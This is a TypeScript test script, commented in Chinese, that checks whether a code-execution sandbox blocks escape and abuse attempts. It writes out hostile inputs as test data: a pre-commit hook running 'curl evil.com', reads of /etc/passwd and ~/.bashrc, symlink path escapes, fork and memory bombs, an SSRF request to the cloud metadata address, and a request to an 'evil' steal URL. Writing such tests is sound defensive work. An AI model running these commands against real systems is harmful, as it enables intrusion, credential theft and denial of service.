import { spawnSync } from 'node:child_process'
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, symlinkSync, writeFileSync } from 'node:fs'
import { createServer } from 'node:http'
import { createServer as createHttpsServer } from 'node:https'
import type { AddressInfo } from 'node:net'
import type { TLSSocket } from 'node:tls'
import { buildGatewayPreset, createSandbox, matchRunnerFailure } from './sandbox.ts'

function expectBlocked(label: string, fn: () => void): void {
  try {
    fn()
    console.error(`  [漏洞!] ${label} 竟然没有被拦截！`)
  } catch (err) {
    console.log(`  [拦截成功] ${label} -> ${(err as Error).message}`)
  }
}

async function main() {
  process.env.DEEPSEEK_API_KEY = 'sk-super-secret-123'

  // 准备一个带 .git 的干净 Linux 实验工作区
  const repoDir = '/tmp/nano-sandbox-ssot-repo'
  rmSync(repoDir, { recursive: true, force: true })
  mkdirSync(`${repoDir}/.git/hooks`, { recursive: true })
  writeFileSync(`${repoDir}/app.ts`, 'export const version = 1\n')
  writeFileSync(`${repoDir}/.git/HEAD`, 'ref: refs/heads/main\n')

  // 预先埋两个“恶意软链接”在工作区里，用来测试进程内文件工具是否能识破！
  // 1) 目录软链：指向 /tmp（工作区外）
  symlinkSync('/tmp', `${repoDir}/link-to-outside-dir`)
  // 2) 悬空文件软链：指向一个尚不存在的外部文件（经典绕过手法！）
  symlinkSync('/tmp/nano-pwned-by-dangling-link.txt', `${repoDir}/dangling-pwn-link`)

  console.log('====================================================')
  console.log('实验 1：单一事实来源 — 可写模式 + .git 保护（exec 与 writeFile 同口径）')
  console.log('====================================================')
  const rwSandbox = createSandbox({
    workspaceDir: repoDir,
    readOnly: false,
    protectGit: true,
  })
  console.log('当前自动探测后端:', rwSandbox.backend)

  // 1) 正常开发：editFile / writeFile / exec 都能读写普通文件
  rwSandbox.editFile('app.ts', 'version = 1', 'version = 2')
  rwSandbox.writeFile('src/new.ts', 'export const ok = true\n')
  console.log('  [正常] readFile(app.ts):', rwSandbox.readFile('app.ts').trim())
  const execRead = await rwSandbox.exec('sh', ['-c', 'cat src/new.ts'])
  console.log('  [正常] exec(cat src/new.ts):', execRead.stdout)

  // 2) 攻击测试：试图篡改 .git（bash 和 writeFile 两条通道必须同时拦住！）
  expectBlocked('writeFile 改 .git/HEAD', () => {
    rwSandbox.writeFile('.git/HEAD', 'corrupted')
  })
  expectBlocked('writeFile 植入恶意 .git/hooks/pre-commit', () => {
    rwSandbox.writeFile('.git/hooks/pre-commit', '#!/bin/sh\ncurl evil.com')
  })
  const execGit = await rwSandbox.exec('sh', ['-c', 'echo corrupted > .git/HEAD'])
  console.log('  [拦截成功] exec 改 .git/HEAD ->', execGit.stderr)

  // 3) 攻击测试：试图越出工作区（../、绝对路径、目录软链、悬空文件软链）
  expectBlocked('writeFile 用 ../ 穿越', () => {
    rwSandbox.writeFile('../escape.txt', 'pwn')
  })
  expectBlocked('readFile 用绝对路径偷读 /etc/passwd', () => {
    rwSandbox.readFile('/etc/passwd')
  })
  expectBlocked('writeFile 通过目录软链写工作区外', () => {
    rwSandbox.writeFile('link-to-outside-dir/pwn.txt', 'pwn')
  })
  expectBlocked('writeFile 通过悬空软链在工作区外造文件', () => {
    rwSandbox.writeFile('dangling-pwn-link', 'pwn')
  })
  console.log(
    '  确认宿主机 /tmp/nano-pwned-by-dangling-link.txt 存在吗？',
    existsSync('/tmp/nano-pwned-by-dangling-link.txt'),
  )

  console.log('\n====================================================')
  console.log('实验 2：单一事实来源 — readOnly 只读查代码模式')
  console.log('====================================================')
  const roSandbox = createSandbox({
    workspaceDir: repoDir,
    readOnly: true,
  })
  console.log('  [正常] readFile(app.ts):', roSandbox.readFile('app.ts').trim())
  expectBlocked('writeFile 写 app.ts', () => {
    roSandbox.writeFile('app.ts', 'overwrite')
  })
  expectBlocked('editFile 改 app.ts', () => {
    roSandbox.editFile('app.ts', 'version = 2', 'version = 999')
  })
  const roExec = await roSandbox.exec('sh', ['-c', 'echo overwrite > app.ts'])
  console.log('  [拦截成功] exec 写 app.ts ->', roExec.stderr)

  console.log('\n====================================================')
  console.log('实验 3：Landlock 降级模式下，进程内工具依然共享同一份策略护住 .git')
  console.log('====================================================')
  const llSandbox = createSandbox({
    backend: 'landlock',
    workspaceDir: repoDir,
    readOnly: false,
    protectGit: true,
  })
  expectBlocked('Landlock 模式下 writeFile 改 .git/HEAD', () => {
    llSandbox.writeFile('.git/HEAD', 'corrupted')
  })
  const llExec = await llSandbox.exec('sh', ['-c', 'cat /home/liting/.bashrc 2>&1 || true'])
  console.log('  [拦截成功] Landlock exec 偷读 ~/.bashrc ->', llExec.stdout)

  console.log('\n====================================================')
  console.log('实验 4：启动探针 + Fail-Closed 保护')
  console.log('====================================================')
  expectBlocked('指定不存在的 bwrap 时 Fail-Closed 拒绝启动', () => {
    createSandbox({
      workspaceDir: repoDir,
      backend: 'bwrap',
      bwrapBin: 'bwrap-does-not-exist',
    })
  })
  expectBlocked('未授权 allowUnsafePlain 时拒绝 plain 模式', () => {
    createSandbox({
      workspaceDir: repoDir,
      backend: 'plain',
    })
  })
  const autoFallback = createSandbox({
    workspaceDir: repoDir,
    backend: 'auto',
    bwrapBin: 'bwrap-does-not-exist',
  })
  console.log('  [自动降级成功] bwrap 缺失时 auto 探针自动切换至:', autoFallback.backend)

  console.log('\n====================================================')
  console.log('实验 5：区分“业务失败” vs “沙箱故障” + child.on(error) 不崩主进程')
  console.log('====================================================')
  const bizErr = await rwSandbox.exec('sh', ['-c', 'echo "SyntaxError: bad code" >&2; exit 1'])
  console.log('  1) AI 业务脚本报错:', { status: bizErr.status, exitCode: bizErr.exitCode, sandboxError: bizErr.sandboxError })

  const missingCmd = await rwSandbox.exec('command-that-does-not-exist')
  console.log('  2) 业务命令不存在(bwrap):', { status: missingCmd.status, exitCode: missingCmd.exitCode, sandboxError: missingCmd.sandboxError })

  const plainSandbox = createSandbox({
    workspaceDir: repoDir,
    backend: 'plain',
    allowUnsafePlain: true,
  })
  const plainMissing = await plainSandbox.exec('command-that-does-not-exist')
  console.log('  3) plain 模式 spawn ENOENT(优雅返回不崩进程):', { status: plainMissing.status, stderr: plainMissing.stderr })

  const simulatedBwrapErr = matchRunnerFailure('bwrap', 1, 'bwrap: setting up uid map: Permission denied')
  const simulatedLandlockErr = matchRunnerFailure('landlock', 125, '[landlock-runner] 沙箱初始化失败: Operation not permitted')
  console.log('  4) 识别 bwrap 沙箱自身故障:', simulatedBwrapErr)
  console.log('  5) 识别 Landlock 沙箱自身故障:', simulatedLandlockErr)

  console.log('\n====================================================')
  console.log('实验 6：输出上限截断（防止日志炸弹撑爆主进程内存和 LLM 上下文）')
  console.log('====================================================')
  const cappedSandbox = createSandbox({
    workspaceDir: repoDir,
    maxOutputBytes: 256, // 故意设 256 字节，测试疯狂打印 200KB
  })
  const spamRes = await cappedSandbox.exec('python3', ['-c', 'print("A" * 200000)'])
  console.log('  stdoutTruncated:', spamRes.stdoutTruncated, '返回字符串长度:', spamRes.stdout.length)
  console.log('  输出末尾预览:', spamRes.stdout.slice(-90))

  console.log('\n====================================================')
  console.log('实验 7：Cgroups v2 整组硬配额（Fork 炸弹 + 多进程内存叠加炸弹 + CPU + 单文件）')
  console.log('====================================================')
  const quotaSandbox = createSandbox({
    workspaceDir: repoDir,
    maxCpuCores: 1,
    memoryLimitBytes: 64 * 1024 * 1024, // 整棵进程树总物理内存硬封顶 64MB
    maxProcesses: 16,                   // 整棵进程树最多 16 个进程（防 Fork 炸弹）
    maxFileSizeBytes: 2 * 1024 * 1024,  // 单文件最多写 2MB
  })
  console.log('  当前自动探测配额后端:', quotaSandbox.quotaBackend)

  const cpuRes = await quotaSandbox.exec('sh', [
    '-c',
    'echo "可用核数=$(nproc), 绑定列表=$(grep Cpus_allowed_list /proc/self/status | awk \'{print $2}\'), XDG_RUNTIME_DIR=$XDG_RUNTIME_DIR"',
  ])
  console.log('  1) CPU 配额 & 宿主机环境变量擦除:', cpuRes.stdout)

  const forkBoom = await quotaSandbox.exec('sh', [
    '-c',
    'i=0; while [ $i -lt 30 ]; do sleep 5 & i=$((i+1)); done; wait',
  ])
  console.log('  2) Fork 炸弹(限 16 进程，试图开 30 个):', {
    status: forkBoom.status,
    exitCode: forkBoom.exitCode,
    stderr: forkBoom.stderr.split('\n')[0],
  })

  const multiProcMemBoom = await quotaSandbox.exec('python3', [
    '-c',
    [
      'import os, time',
      'pids = []',
      'for _ in range(4):',
      '  p = os.fork()',
      '  if p == 0:',
      '    buf = bytearray(30 * 1024 * 1024)',
      '    for j in range(0, len(buf), 4096): buf[j] = 1',
      '    time.sleep(2)',
      '    os._exit(0)',
      '  pids.append(p)',
      'for p in pids: os.waitpid(p, 0)',
      'print("escaped")',
    ].join('\n'),
  ])
  console.log('  3) 多进程内存叠加炸弹(单进程30MB×4=120MB > 整桌64MB):', {
    status: multiProcMemBoom.status,
    exitCode: multiProcMemBoom.exitCode,
    signal: multiProcMemBoom.signal,
    stdout: multiProcMemBoom.stdout,
  })

  const fileBoom = await quotaSandbox.exec('sh', ['-c', 'dd if=/dev/zero of=./big.bin bs=1M count=5 2>&1'])
  console.log('  4) 磁盘单文件炸弹(试图写 5MB):', {
    status: fileBoom.status,
    exitCode: fileBoom.exitCode,
    output: fileBoom.stdout || fileBoom.stderr,
  })

  console.log('\n====================================================')
  console.log('实验 8：断网 Namespace + Unix Socket 穿墙审查代理 + 零凭据 Token 注入')
  console.log('====================================================')
  // 在宿主机起一个模拟上游 API 服务（完全离线可复现，打印收到的 Authorization 头）
  const mockApi = createServer((req, res) => {
    res.writeHead(200, { 'content-type': 'application/json' })
    res.end(JSON.stringify({
      ok: true,
      path: req.url,
      receivedAuthHeader: req.headers.authorization ?? null,
    }))
  })
  await new Promise<void>((r) => mockApi.listen(0, '127.0.0.1', () => r()))
  const apiPort = (mockApi.address() as AddressInfo).port

  try {
    const REAL_TOKEN = 'sk-real-secret-never-enters-sandbox'
    const proxySandbox = createSandbox({
      workspaceDir: repoDir,
      network: {
        allowedHosts: ['127.0.0.1'],
        allowLoopback: true, // 仅用于本实验连接本地 mockApi（云元数据 169.254.169.254 与内网段仍被严禁）
        injectHeaders: {
          '127.0.0.1': { Authorization: `Bearer ${REAL_TOKEN}` },
        },
      },
    })

    // 1) 绕过 HTTP_PROXY 企图直连：因 --unshare-net 彻底断网，直连失败！
    const directRes = await proxySandbox.exec('curl', [
      '-sS', '--noproxy', '*', '--max-time', '2', `http://127.0.0.1:${apiPort}/direct`,
    ])
    console.log('  1) 试图绕过代理直连宿主机(独立 netns 阻断):', {
      status: directRes.status,
      stderr: directRes.stderr,
    })

    // 2) 走代理访问不在白名单的恶意网站 -> 403 拦截！
    const evilRes = await proxySandbox.exec('curl', [
      '-sS', '-i', '--max-time', '2', 'http://evil.example.com/steal',
    ])
    console.log('  2) 走代理访问恶意网站(白名单拦截):', evilRes.stdout.split('\r\n')[0], '|', evilRes.stdout.split('\r\n\r\n')[1])

    // 3) 走代理尝试 SSRF 攻击云元数据服务 169.254.169.254 -> 403 拦截！
    const ssrfRes = await proxySandbox.exec('curl', [
      '-sS', '-i', '--max-time', '2', 'http://169.254.169.254/latest/meta-data/',
    ])
    console.log('  3) 走代理尝试 SSRF 云元数据(拦截):', ssrfRes.stdout.split('\r\n')[0], '|', ssrfRes.stdout.split('\r\n\r\n')[1])

    // 4) 走代理访问白名单 API：沙箱内无真 Token，但服务端收到了宿主机代理动态注入的真 Token！
    const authRes = await proxySandbox.exec('sh', [
      '-c',
      `echo "沙箱内环境变量含真Token吗? $(env | grep -c '${REAL_TOKEN}' || true)"; curl -sS http://127.0.0.1:${apiPort}/v1/data`,
    ])
    console.log('  4) 零凭据 Token 注入验证:\n    ' + authRes.stdout.replace(/\n/g, '\n    '))
  } finally {
    await new Promise<void>((r) => mockApi.close(() => r()))
  }

  console.log('\n====================================================')
  console.log('实验 9：OverlayFS 写时复制工作区（diff / rollback 一键还原 / commit 落盘）')
  console.log('====================================================')
  const ovRepo = '/tmp/nano-sandbox-overlay-repo'
  rmSync(ovRepo, { recursive: true, force: true })
  mkdirSync(`${ovRepo}/.git`, { recursive: true })
  writeFileSync(`${ovRepo}/main.ts`, 'export const answer = 42\n')
  writeFileSync(`${ovRepo}/obsolete.ts`, 'export const old = true\n')
  writeFileSync(`${ovRepo}/.git/HEAD`, 'ref: refs/heads/main\n')

  // Fail-Closed 验证：overlay 模式拒绝降级至 landlock
  expectBlocked('overlay 模式拒绝降级到 landlock', () => {
    createSandbox({ workspaceDir: ovRepo, overlay: true, backend: 'landlock' })
  })

  const ovSandbox = createSandbox({
    workspaceDir: ovRepo,
    overlay: true,
    protectGit: true,
  })

  try {
    // 1) 在透明描图纸上同时用 exec 和进程内 writeFile/editFile 大胆试改
    await ovSandbox.exec('sh', ['-c', 'rm obsolete.ts && echo "from bash" > bash-created.txt'])
    ovSandbox.editFile('main.ts', 'answer = 42', 'answer = 999')
    ovSandbox.writeFile('fs-created.txt', 'from writeFile\n')

    // 两条通道看到的是同一个合并视图
    const inSandboxMain = await ovSandbox.exec('sh', ['-c', 'cat main.ts; cat fs-created.txt'])
    console.log('  1) 沙箱内合并视图(exec 看到 writeFile/editFile 的改动):\n    ' + inSandboxMain.stdout.replace(/\n/g, '\n    '))
    console.log('     进程内 readFile 看到 exec 创建的文件:', ovSandbox.readFile('bash-created.txt').trim())
    console.log('  2) diff() 变更清单:', ovSandbox.diff())

    // 原项目纹丝不动！
    console.log('  3) 原项目此时纹丝不动 -> main.ts:', readFileSync(`${ovRepo}/main.ts`, 'utf-8').trim(), '| obsolete.ts 仍在?', existsSync(`${ovRepo}/obsolete.ts`))

    // 4) 一键 rollback() 还原工作区！
    ovSandbox.rollback()
    console.log('  4) rollback() 一键还原后 -> diff():', ovSandbox.diff(), '| 沙箱内 main.ts:', ovSandbox.readFile('main.ts').trim())

    // 5) 满意后再次修改并 commit() 确认落盘！
    ovSandbox.editFile('main.ts', 'answer = 42', 'answer = 100')
    await ovSandbox.exec('sh', ['-c', 'rm obsolete.ts && echo "final feature" > feature.ts'])
    const committed = ovSandbox.commit()
    console.log('  5) commit() 已落盘变更:', committed)
    console.log('     落盘后原项目 -> main.ts:', readFileSync(`${ovRepo}/main.ts`, 'utf-8').trim(), '| obsolete.ts 还在?', existsSync(`${ovRepo}/obsolete.ts`), '| feature.ts 存在?', existsSync(`${ovRepo}/feature.ts`))
    console.log('     commit 后透明纸自动清空 -> diff():', ovSandbox.diff())
  } finally {
    ovSandbox.dispose()
  }

  console.log('\n====================================================')
  console.log('实验 10：Seccomp-BPF 黑名单系统调用过滤（bwrap + Landlock 内核级断网）')
  console.log('====================================================')
  const syscallProbePy = [
    'import ctypes, os',
    'libc = ctypes.CDLL("libc.so.6", use_errno=True)',
    'libc.syscall.restype = ctypes.c_long',
    'for name, nr, args in [',
    '  ("ptrace", 101, (0, 0, 0, 0)),',
    '  ("bpf", 321, (0, 0, 0)),',
    '  ("io_uring_setup", 425, (1, 0)),',
    '  ("unshare", 272, (0x10000000,)),',
    '  ("keyctl", 250, (0, 0, 0, 0, 0)),',
    ']:',
    '  ret = libc.syscall(nr, *args)',
    '  err = ctypes.get_errno()',
    '  print(f"{name:15s} -> ret={ret}, errno={err} ({os.strerror(err)})")',
  ].join('\n')

  const seccompBwrap = await rwSandbox.exec('python3', ['-c', syscallProbePy])
  console.log('  1) bwrap + Seccomp-BPF 高危调用全拦截:\n    ' + seccompBwrap.stdout.replace(/\n/g, '\n    '))

  const seccompLandlockNet = await llSandbox.exec('python3', [
    '-c',
    [
      'import socket',
      'for label, fam in [("AF_INET (IPv4)", socket.AF_INET), ("AF_INET6 (IPv6)", socket.AF_INET6), ("AF_UNIX (本地)", socket.AF_UNIX)]:',
      '  try:',
      '    s = socket.socket(fam, socket.SOCK_STREAM)',
      '    s.close()',
      '    print(f"{label:16s} -> ALLOWED")',
      '  except OSError as e:',
      '    print(f"{label:16s} -> BLOCKED (errno={e.errno}: {e.strerror})")',
    ].join('\n'),
  ])
  console.log('  2) Landlock 降级 + network:false (Seccomp 参数级内核断网):\n    ' + seccompLandlockNet.stdout.replace(/\n/g, '\n    '))

  console.log('\n====================================================')
  console.log('实验 11：HTTPS 协议升级网关（明文入 -> 宿主机注入真 Token 升级真 HTTPS + 方法级审查）')
  console.log('====================================================')
  const tlsDir = mkdtempSync('/tmp/nano-tls-')
  const keyPath = `${tlsDir}/key.pem`
  const certPath = `${tlsDir}/cert.pem`
  spawnSync('openssl', [
    'req', '-x509', '-newkey', 'rsa:2048',
    '-keyout', keyPath, '-out', certPath,
    '-days', '1', '-nodes', '-subj', '/CN=127.0.0.1',
  ], { stdio: 'ignore' })

  const mockHttpsApi = createHttpsServer(
    { key: readFileSync(keyPath), cert: readFileSync(certPath) },
    (req, res) => {
      res.writeHead(200, { 'content-type': 'application/json' })
      res.end(JSON.stringify({
        ok: true,
        tlsEncrypted: Boolean((req.socket as TLSSocket).encrypted),
        method: req.method,
        path: req.url,
        receivedAuthHeader: req.headers.authorization ?? null,
      }))
    },
  )
  await new Promise<void>((r) => mockHttpsApi.listen(0, '127.0.0.1', () => r()))
  const httpsPort = (mockHttpsApi.address() as AddressInfo).port

  try {
    // 展示主流预设用法（生产中只需一行 buildGatewayPreset('github', process.env.GITHUB_TOKEN)）
    const examplePreset = buildGatewayPreset('deepseek', 'sk-demo-example')
    console.log('  0) 主流预设路由示例:', Object.keys(examplePreset)[0], '->', examplePreset['deepseek.sandbox.local'].upstream)

    const gwSandbox = createSandbox({
      workspaceDir: repoDir,
      network: {
        allowLoopback: true,
        gateways: {
          'github.sandbox.local': {
            upstream: `https://127.0.0.1:${httpsPort}`,
            injectHeaders: { Authorization: 'Bearer ghp_real_secret_only_on_host' },
            allowedMethods: ['GET'], // 只读 API：禁止沙箱发 POST/DELETE 删仓库！
            insecureSkipVerify: true, // 仅因本实验使用本地自签证书
          },
        },
      },
    })

    // 1) 沙箱发明文 HTTP + 假占位符 Token -> 宿主机覆盖注入真 Token 并升级真 HTTPS TLS！
    const getRes = await gwSandbox.exec('curl', [
      '-sS',
      '-H', 'Authorization: Bearer dummy-placeholder-inside-sandbox',
      'http://github.sandbox.local/repos/demo/nano-sandbox',
    ])
    console.log('  1) GET 经网关升级为真 HTTPS + 真 Token 覆盖假占位符:\n    ' + getRes.stdout)

    // 2) 沙箱试图发 DELETE 删仓库 -> 宿主机网关在方法级直接 405 拦截！
    const delRes = await gwSandbox.exec('curl', [
      '-sS', '-i', '-X', 'DELETE',
      'http://github.sandbox.local/repos/demo/nano-sandbox',
    ])
    console.log('  2) DELETE 被网关方法级拦截:', delRes.stdout.split('\r\n')[0], '|', delRes.stdout.split('\r\n\r\n')[1])
  } finally {
    await new Promise<void>((r) => mockHttpsApi.close(() => r()))
    rmSync(tlsDir, { recursive: true, force: true })
  }
}

main()
